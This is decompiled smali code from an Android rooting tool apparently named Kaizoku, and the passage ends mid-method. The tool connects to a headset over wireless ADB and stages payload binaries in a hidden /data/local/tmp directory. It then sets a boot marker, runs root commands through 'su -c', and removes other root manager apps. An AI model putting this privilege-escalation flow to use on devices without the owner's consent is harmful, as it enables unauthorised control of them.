.method private static rootText(Ljava/lang/String;)Ljava/lang/String;
    .locals 4

    .line 504
    invoke-static {}, Lcom/kaizo/lol/Adb;->connected()Z

    move-result v0

    if-eqz v0, :cond_5

    .line 506
    :try_start_0
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->sq(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "su -c "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " 2>&1"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    const/16 v1, 0x7530

    invoke-static {v0, v1}, Lcom/kaizo/lol/Adb;->shell(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object v0

    .line 507
    invoke-virtual {v0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStdout()Ljava/lang/String;

    move-result-object v1
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    const-string v2, ""

    if-nez v1, :cond_0

    move-object v1, v2

    goto :goto_0

    :cond_0
    :try_start_1
    invoke-virtual {v0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStdout()Ljava/lang/String;

    move-result-object v1

    .line 508
    :goto_0
    invoke-virtual {v0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStderr()Ljava/lang/String;

    move-result-object v3

    if-nez v3, :cond_1

    goto :goto_1

    :cond_1
    invoke-virtual {v0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStderr()Ljava/lang/String;

    move-result-object v2

    .line 509
    :goto_1
    invoke-virtual {v2}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_2

    :goto_2
    goto :goto_3

    :cond_2
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    goto :goto_2

    .line 510
    :goto_3
    invoke-virtual {v0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getExitCode()I

    move-result v0

    if-eqz v0, :cond_4

    invoke-virtual {v1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    if-nez v0, :cond_3

    goto :goto_4

    .line 515
    :cond_3
    goto :goto_5

    .line 511
    :cond_4
    :goto_4
    return-object v1

    .line 513
    :catch_0
    move-exception v0

    .line 517
    :cond_5
    :goto_5
    const/4 v0, 0x1

    invoke-static {v0, p0}, Lcom/kaizo/lol/Shell;->run(ZLjava/lang/String;)Lcom/kaizo/lol/Shell$Out;

    move-result-object p0

    iget-object p0, p0, Lcom/kaizo/lol/Shell$Out;->text:Ljava/lang/String;

    return-object p0
.end method

.method static run(Landroid/content/Context;Lcom/kaizo/lol/Rooter$Listener;)Lcom/kaizo/lol/Rooter$Result;
    .locals 7

    .line 186
    const-string v0, "Stopped: "

    new-instance v1, Lcom/kaizo/lol/Rooter$Result;

    invoke-direct {v1}, Lcom/kaizo/lol/Rooter$Result;-><init>()V

    .line 187
    const-string v2, ""

    sput-object v2, Lcom/kaizo/lol/Rooter;->leftover:Ljava/lang/String;

    .line 188
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->wipeStage(Landroid/content/Context;)V

    .line 190
    const/4 v2, 0x1

    const/4 v3, 0x0

    :try_start_0
    invoke-static {p0}, Lcom/kaizo/lol/Vault;->open(Landroid/content/Context;)Z

    move-result v4

    if-eqz v4, :cond_3

    .line 193
    invoke-static {}, Lcom/kaizo/lol/Adb;->supported()Z

    move-result v4

    if-eqz v4, :cond_2

    .line 196
    invoke-static {}, Lcom/kaizo/lol/Adb;->hasIdentity()Z

    move-result v4

    if-eqz v4, :cond_1

    .line 199
    const-string v4, "== Connecting to the headset\'s ADB shell =="

    invoke-static {p1, v4}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 200
    const-wide/16 v4, 0x61a8

    invoke-static {v4, v5}, Lcom/kaizo/lol/Adb;->ensureConnected(J)Z

    move-result v4

    if-eqz v4, :cond_0

    .line 203
    invoke-static {p0, p1}, Lcom/kaizo/lol/Rooter;->flow(Landroid/content/Context;Lcom/kaizo/lol/Rooter$Listener;)V

    .line 204
    iput-boolean v2, v1, Lcom/kaizo/lol/Rooter$Result;->ok:Z

    .line 205
    invoke-static {}, Lcom/kaizo/lol/Rooter;->leftoverNote()Ljava/lang/String;

    move-result-object v4

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    const-string v6, "Root is on. Kaizoku\'s built-in KumperSU root is running."

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    iput-object v4, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    goto :goto_0

    .line 201
    :cond_0
    new-instance v4, Ljava/io/IOException;

    const-string v5, "No ADB shell. Turn on Wireless debugging on the headset, then press Root again."

    invoke-direct {v4, v5}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v4

    .line 197
    :cond_1
    new-instance v4, Ljava/io/IOException;

    const-string v5, "Kaizoku is not paired yet. Open Setup, turn on Wireless debugging and pair with the six-digit code."

    invoke-direct {v4, v5}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v4

    .line 194
    :cond_2
    new-instance v4, Ljava/io/IOException;

    const-string v5, "Wireless debugging pairing needs Android 12 or later."

    invoke-direct {v4, v5}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v4

    .line 191
    :cond_3
    new-instance v4, Ljava/io/IOException;

    const-string v5, "Kaizoku\'s protected files could not be opened. Install the original APK again."

    invoke-direct {v4, v5}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v4
    :try_end_0
    .catch Lcom/kaizo/lol/Rooter$AlreadyRoot; {:try_start_0 .. :try_end_0} :catch_1
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 228
    :catchall_0
    move-exception p1

    goto/16 :goto_2

    .line 223
    :catch_0
    move-exception v2

    .line 224
    :try_start_1
    iput-boolean v3, v1, Lcom/kaizo/lol/Rooter$Result;->ok:Z

    .line 225
    invoke-static {v2}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v2

    iput-object v2, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    .line 226
    iget-object v2, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {p1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 228
    :goto_0
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->wipeStage(Landroid/content/Context;)V

    .line 229
    goto :goto_1

    .line 206
    :catch_1
    move-exception v4

    .line 207
    :try_start_2
    const-string v4, "== Removing root manager apps =="

    invoke-static {p1, v4}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 208
    invoke-static {p1}, Lcom/kaizo/lol/Rooter;->purgeManagers(Lcom/kaizo/lol/Rooter$Listener;)V

    .line 209
    invoke-static {}, Lcom/kaizo/lol/Rooter;->renamedRuntimeRunning()Z

    move-result v4

    if-eqz v4, :cond_4

    .line 210
    iput-boolean v2, v1, Lcom/kaizo/lol/Rooter$Result;->ok:Z

    .line 211
    invoke-static {}, Lcom/kaizo/lol/Rooter;->leftoverNote()Ljava/lang/String;

    move-result-object p1

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "Root is already on for this boot."

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    iput-object p1, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    goto :goto_0

    .line 216
    :cond_4
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->removeOldRunner(Landroid/content/Context;)V

    .line 217
    iput-boolean v3, v1, Lcom/kaizo/lol/Rooter$Result;->ok:Z

    .line 218
    nop

    .line 220
    invoke-static {}, Lcom/kaizo/lol/Rooter;->leftoverNote()Ljava/lang/String;

    move-result-object v2

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "Root is still the previous build\'s runtime for this boot. Restart the headset, then press Root once to start the KumperSU runtime."

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    iput-object v2, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    .line 221
    iget-object v2, v1, Lcom/kaizo/lol/Rooter$Result;->message:Ljava/lang/String;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {p1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    goto :goto_0

    .line 230
    :goto_1
    return-object v1

    .line 228
    :goto_2
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->wipeStage(Landroid/content/Context;)V

    .line 229
    throw p1
.end method

.method private static runStage(Ljava/lang/String;)Ljava/lang/String;
    .locals 3
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 861
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "cd /data/local/tmp/.sx7k || exit 1\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    const v0, 0xea60

    invoke-static {p0, v0}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object p0

    .line 862
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object v0

    .line 863
    const-string v1, "CP_FAIL_"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-nez v1, :cond_0

    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getExitCode()I

    move-result p0

    if-nez p0, :cond_0

    .line 866
    return-object v0

    .line 864
    :cond_0
    new-instance p0, Ljava/io/IOException;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "Staging failed on the headset: "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {p0, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private static secs(J)Ljava/lang/String;
    .locals 3

    .line 1263
    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double p0, p0

    const-wide v1, 0x408f400000000000L    # 1000.0

    div-double/2addr p0, v1

    invoke-static {p0, p1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/Object;

    move-result-object p0

    const-string p1, "%.1f"

    invoke-static {v0, p1, p0}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private static setBootMarker(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    .locals 2
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 938
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "printf \'%s\\n\' \'"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\' > /data/local/tmp/.sx7k/sxb || exit 1\ntest \"$(cat /data/local/tmp/.sx7k/sxb)\" = \'"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    const-string v0, "\' || exit 1\necho BOOT_MARKER_SET\n"

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 941
    const/16 v0, 0x2710

    invoke-static {p1, v0}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object p1

    .line 942
    invoke-static {p1}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object v0

    const-string v1, "BOOT_MARKER_SET"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_0

    invoke-virtual {p1}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getExitCode()I

    move-result v0

    if-nez v0, :cond_0

    .line 945
    const-string p1, "  Boot marker set for this try."

    invoke-static {p0, p1}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 946
    return-void

    .line 943
    :cond_0
    new-instance p0, Ljava/io/IOException;

    invoke-static {p1}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object p1

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "Could not write the one-attempt boot marker: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private static sha256(Ljava/io/File;)Ljava/lang/String;
    .locals 6
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 725
    :try_start_0
    const-string v0, "SHA-256"

    invoke-static {v0}, Ljava/security/MessageDigest;->getInstance(Ljava/lang/String;)Ljava/security/MessageDigest;

    move-result-object v0

    .line 726
    new-instance v1, Ljava/io/FileInputStream;

    invoke-direct {v1, p0}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V
    :try_end_0
    .catch Ljava/security/NoSuchAlgorithmException; {:try_start_0 .. :try_end_0} :catch_0

    .line 727
    const/high16 p0, 0x10000

    :try_start_1
    new-array p0, p0, [B

    .line 729
    :goto_0
    invoke-virtual {v1, p0}, Ljava/io/InputStream;->read([B)I

    move-result v2

    const/4 v3, 0x0

    if-lez v2, :cond_0

    .line 730
    invoke-virtual {v0, p0, v3, v2}, Ljava/security/MessageDigest;->update([BII)V
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    goto :goto_0

    .line 732
    :cond_0
    :try_start_2
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V

    .line 733
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    .line 734
    invoke-virtual {v0}, Ljava/security/MessageDigest;->digest()[B

    move-result-object v0

    array-length v1, v0

    :goto_1
    if-ge v3, v1, :cond_1

    aget-byte v2, v0, v3

    .line 735
    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    const-string v5, "%02x"

    invoke-static {v2}, Ljava/lang/Byte;->valueOf(B)Ljava/lang/Byte;

    move-result-object v2

    filled-new-array {v2}, [Ljava/lang/Object;

    move-result-object v2

    invoke-static {v4, v5, v2}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 734
    add-int/lit8 v3, v3, 0x1

    goto :goto_1

    .line 737
    :cond_1
    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_2
    .catch Ljava/security/NoSuchAlgorithmException; {:try_start_2 .. :try_end_2} :catch_0

    return-object p0

    .line 726
    :catchall_0
    move-exception p0

    :try_start_3
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_1

    goto :goto_2

    :catchall_1
    move-exception v0

    :try_start_4
    invoke-virtual {p0, v0}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_2
    throw p0
    :try_end_4
    .catch Ljava/security/NoSuchAlgorithmException; {:try_start_4 .. :try_end_4} :catch_0

    .line 738
    :catch_0
    move-exception p0

    .line 739
    new-instance p0, Ljava/io/IOException;

    const-string v0, "SHA-256 is not available"

    invoke-direct {p0, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private static shellCanRead(Ljava/lang/String;)Z
    .locals 3

    .line 781
    const/4 v0, 0x0

    :try_start_0
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "test -r \""

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "/groot_run\" && test -r \""

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    const-string v1, "/sl_core64\" && echo STAGE_READ"

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    const/16 v1, 0x2710

    invoke-static {p0, v1}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object p0

    .line 783
    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getExitCode()I

    move-result v1

    if-nez v1, :cond_0

    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStdout()Ljava/lang/String;

    move-result-object p0

    const-string v1, "STAGE_READ"

    invoke-virtual {p0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    if-eqz p0, :cond_0

    const/4 v0, 0x1

    :cond_0
    return v0

    .line 784
    :catch_0
    move-exception p0

    .line 785
    return v0
.end method

.method private static shellText(Ljava/lang/String;I)Ljava/lang/String;
    .locals 0
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 1248
    invoke-static {p0, p1}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object p0

    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private static sq(Ljava/lang/String;)Ljava/lang/String;
    .locals 2

    .line 522
    const-string v0, "\'\\\'\'"

    const-string v1, "\'"

    invoke-virtual {p0, v1, v0}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object p0

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private static stageFiles(Lcom/kaizo/lol/Rooter$Listener;Lcom/kaizo/lol/Profile;Ljava/lang/String;Ljava/util/Map;)V
    .locals 16
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Lcom/kaizo/lol/Rooter$Listener;",
            "Lcom/kaizo/lol/Profile;",
            "Ljava/lang/String;",
            "Ljava/util/Map<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;)V"
        }
    .end annotation

    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 877
    move-object/from16 v0, p0

    move-object/from16 v1, p1

    move-object/from16 v2, p2

    invoke-interface/range {p3 .. p3}, Ljava/util/Map;->keySet()Ljava/util/Set;

    move-result-object v3

    invoke-static {v1, v3}, Lcom/kaizo/lol/Rooter;->prepareAndHash(Lcom/kaizo/lol/Profile;Ljava/util/Collection;)Ljava/util/Map;

    move-result-object v3

    .line 878
    new-instance v4, Ljava/util/ArrayList;

    invoke-direct {v4}, Ljava/util/ArrayList;-><init>()V

    .line 879
    invoke-interface/range {p3 .. p3}, Ljava/util/Map;->entrySet()Ljava/util/Set;

    move-result-object v5

    invoke-interface {v5}, Ljava/util/Set;->iterator()Ljava/util/Iterator;

    move-result-object v5

    :goto_0
    invoke-interface {v5}, Ljava/util/Iterator;->hasNext()Z

    move-result v6

    if-eqz v6, :cond_3

    invoke-interface {v5}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v6

    check-cast v6, Ljava/util/Map$Entry;

    .line 880
    if-nez v3, :cond_0

    const/4 v7, 0x0

    goto :goto_1

    :cond_0
    invoke-interface {v6}, Ljava/util/Map$Entry;->getKey()Ljava/lang/Object;

    move-result-object v7

    invoke-interface {v3, v7}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v7

    check-cast v7, Ljava/lang/String;

    .line 881
    :goto_1
    if-eqz v7, :cond_1

    invoke-interface {v6}, Ljava/util/Map$Entry;->getValue()Ljava/lang/Object;

    move-result-object v8

    check-cast v8, Ljava/lang/String;

    invoke-virtual {v7, v8}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    move-result v7

    if-nez v7, :cond_2

    .line 882
    :cond_1
    invoke-interface {v6}, Ljava/util/Map$Entry;->getKey()Ljava/lang/Object;

    move-result-object v6

    check-cast v6, Ljava/lang/String;

    invoke-interface {v4, v6}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 884
    :cond_2
    goto :goto_0

    .line 887
    :cond_3
    invoke-interface {v4}, Ljava/util/List;->isEmpty()Z

    move-result v3

    .line 888
    iget-object v5, v1, Lcom/kaizo/lol/Profile;->runner:Ljava/lang/String;

    invoke-interface {v4, v5}, Ljava/util/List;->contains(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_4

    .line 889
    iget-object v5, v1, Lcom/kaizo/lol/Profile;->runner:Ljava/lang/String;

    invoke-interface {v4, v5}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 891
    :cond_4
    if-eqz v3, :cond_5

    .line 892
    invoke-interface/range {p3 .. p3}, Ljava/util/Map;->size()I

    move-result v3

    add-int/lit8 v3, v3, -0x1

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    const-string v6, "  Payload is already staged on the headset; "

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v5, " file hashes match. Refreshing the runner script."

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v0, v3}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 896
    :cond_5
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    .line 897
    sget-object v5, Lcom/kaizo/lol/Rooter;->ASSETS:[Ljava/lang/String;

    array-length v6, v5

    const/4 v8, 0x0

    :goto_2
    const-string v9, "\" \"/data/local/tmp/"

    if-ge v8, v6, :cond_9

    aget-object v10, v5, v8

    .line 898
    invoke-static {v1, v10}, Lcom/kaizo/lol/Rooter;->deviceName(Lcom/kaizo/lol/Profile;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    .line 899
    invoke-interface {v4, v11}, Ljava/util/List;->contains(Ljava/lang/Object;)Z

    move-result v12

    if-nez v12, :cond_6

    .line 900
    const/4 v7, 0x0

    goto/16 :goto_4

    .line 902
    :cond_6
    new-instance v12, Ljava/lang/StringBuilder;

